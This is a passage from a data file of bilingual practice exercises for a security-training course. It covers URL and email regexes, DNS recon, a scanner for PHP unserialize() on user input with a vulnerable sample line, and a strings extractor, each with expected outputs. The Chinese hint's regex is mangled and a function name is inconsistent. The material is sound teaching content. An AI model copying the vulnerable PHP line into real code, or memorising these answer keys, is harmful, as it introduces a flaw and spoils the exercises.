    "titleEn": "Regex URL/Email Extraction",
    "category": "编程基础",
    "categoryEn": "Programming",
    "difficulty": 2,
    "lang": "Python",
    "question": "编写函数 extract_urls(text)，从一段文本中提取所有 URL（http/https）。URL 可能包含端口号和路径。同时编写 extract_email(text) 提取所有邮箱地址。",
    "questionEn": "Write extract_urls(text) for HTTP(S) URLs and extract_email(text) for email addresses. URLs may have ports and paths.",
    "hint": "URL 正则：https?://[\\w.-]+(?::\\d+)?(?:/[\\w./?=&%-]*)?；邮箱正则：[\\w.+-]+@[\\w-]+\\.[\\w.]+。用 re.findall。",
    "hintEn": "URL: https?://[\\w.-]+(?::\\d+)?(?:/[\\w./?=&%-]*)? ; Email: [\\w.+-]+@[\\w-]+\\.[\\w.]+",
    "test": "extract_urls",
    "starter": "import re\n\ndef extract_urls(text):\n    # 返回 URL 列表\n    pass\n\ndef extract_emails(text):\n    # 返回邮箱列表\n    pass\n\nsample = \"Visit https://example.com:8080/path or email admin@cyberedu.com\"\nprint(extract_urls(sample))\nprint(extract_emails(sample))",
    "starterEn": "import re\n\ndef extract_urls(text):\n    # Return URL list\n    pass\n\ndef extract_emails(text):\n    # Return email list\n    pass\n\nsample = \"Visit https://example.com:8080/path or email admin@cyberedu.com\"\nprint(extract_urls(sample))\nprint(extract_emails(sample))",
    "expected": "['https://example.com:8080/path']\n['admin@cyberedu.com']"
  },
  {
    "id": "prac-08",
    "title": "DNS 解析查询",
    "titleEn": "DNS Lookup Query",
    "category": "网络",
    "categoryEn": "Networking",
    "difficulty": 2,
    "lang": "Python",
    "question": "编写函数 dns_lookup(domain)，返回该域名的所有 A 记录（IPv4）和 MX 记录（邮件服务器）。这是渗透测试中信息收集的常用操作——了解目标的 DNS 配置可以发现子域名和邮件基础设施。",
    "questionEn": "Write dns_lookup(domain) returning A records and MX records. Common recon in pentesting.",
    "hint": "使用 socket.getaddrinfo() 获取 A 记录；MX 记录需要 dns.resolver 模块（pip install dnspython）。",
    "hintEn": "socket.getaddrinfo() for A records; dns.resolver for MX (pip install dnspython).",
    "test": "dns_lookup",
    "starter": "import socket\n\ndef dns_lookup(domain):\n    a_records = []  # IPv4 地址列表\n    mx_records = []  # 邮件服务器列表\n    # 你的代码\n    return {'A': a_records, 'MX': mx_records}\n\nresult = dns_lookup('example.com')\nprint(result)",
    "starterEn": "import socket\n\ndef dns_lookup(domain):\n    a_records = []  # IPv4 addresses\n    mx_records = []  # Mail servers\n    # Your code\n    return {'A': a_records, 'MX': mx_records}\n\nresult = dns_lookup('example.com')\nprint(result)",
    "expected": null
  },
  {
    "id": "prac-09",
    "title": "PHP 反序列化检测",
    "titleEn": "PHP Deserialization Detection",
    "category": "Web安全",
    "categoryEn": "Web Security",
    "difficulty": 3,
    "lang": "Python",
    "questionEn": "Write detect_unserialize_risk(php_code) to find dangerous unserialize() calls on user input (superglobals). Return line numbers.",
    "hintEn": "Regex: r'unserialize\\s*\\(\\s*(\\$_(?:GET|POST|REQUEST|COOKIE)[^)]*)\\)'",
    "question": "编写函数 detect_unserialize_risk(php_code)，扫描 PHP 代码中所有使用 unserialize() 的位置，检查是否对用户可控数据直接反序列化。返回所有危险调用点的列表（行号和代码片段）。",
    "hint": "用正则 r'unserializes*(\\s*(\\$_(?:GET|POST|REQUEST|COOKIE)[^)]*)\\)' 匹配对超全局变量的直接反序列化。",
    "test": "detect_unserialize_risk",
    "starter": "import re\n\ndef detect_unserialize_risk(php_code):\n    risks = []\n    # 你的代码\n    return risks\n\ncode = '''<?php\n$obj = unserialize($_GET['data']);\n$safe = unserialize(file_get_contents('config.dat'));\n?>'''\nfor risk in detect_unserialize_risk(code):\n    print(risk['line'])",
    "starterEn": "import re\n\ndef detect_unserialize_risk(php_code):\n    risks = []\n    # Your code\n    return risks\n\ncode = '''<?php\n$obj = unserialize($_GET['data']);\n$safe = unserialize(file_get_contents('config.dat'));\n?>'''\nfor risk in detect_unserialize_risk(code):\n    print(risk['line'])",
    "expected": "2"
  },
  {
    "id": "prac-10",
    "title": "逆向基础：字符串提取",
    "titleEn": "Reverse: String Extraction",
    "category": "逆向工程",
    "categoryEn": "Reverse Engineering",
    "difficulty": 2,
    "lang": "Python",
    "questionEn": "Write extract_strings(filepath, min_len=4) simulating Linux strings: extract consecutive printable ASCII strings from binary files.",
    "hintEn": "Read byte by byte, check 0x20-0x7E range. Consecutive printable chars form a string.",
    "question": "编写函数 extract_strings(filepath, min_len=4)，模拟 Linux strings 命令的基础功能：从二进制文件中提取长度 >= min_len 的连续可打印 ASCII 字符串。这是逆向分析的第一步——快速发现硬编码的 URL、文件名和密钥。",
    "hint": "逐字节读取文件，判断字节是否在可打印 ASCII 范围（0x20~0x7E），连续的可打印字符组成字符串。",
    "test": "extract_strings",
    "starter": "def extract_strings(filepath, min_len=4):\n    strings_found = []\n    # 你的代码\n    return strings_found\n\nfrom tempfile import TemporaryDirectory\nfrom pathlib import Path\nwith TemporaryDirectory() as directory:\n    sample = Path(directory) / 'sample.bin'\n    sample.write_bytes(b'\\x00CYBER\\xffEDU!\\x00')\n    for text in extract_strings(sample):\n        print(text)",
    "starterEn": "def extract_strings(filepath, min_len=4):\n    strings_found = []\n    # Your code\n    return strings_found\n\nfrom tempfile import TemporaryDirectory\nfrom pathlib import Path\nwith TemporaryDirectory() as directory:\n    sample = Path(directory) / 'sample.bin'\n    sample.write_bytes(b'\\x00CYBER\\xffEDU!\\x00')\n    for text in extract_strings(sample):\n        print(text)",
    "expected": "CYBER\nEDU!"
  }
];

if (typeof module !== 'undefined' && module.exports) {
  for (const mod of MODULES) for (const lang of ['zh', 'en']) {
    registerLessonPack(lang, require('./lessons/' + mod.id + '.' + lang + '.js'));
  }
  module.exports = {
    injectGlossary,
    SECTION_CONTENT,
    SECTION_CONTENT_EN,
    GLOSSARY,
    MODULES,
    CTF_CHALLENGES,
    PRACTICES,
    SECTION_CHECKPOINTS,
    SECTION_CHECKPOINTS_EN,
    BEGINNER_LESSONS,
    SECTION_TASKS,
    SECTION_TASKS_EN
  };
}
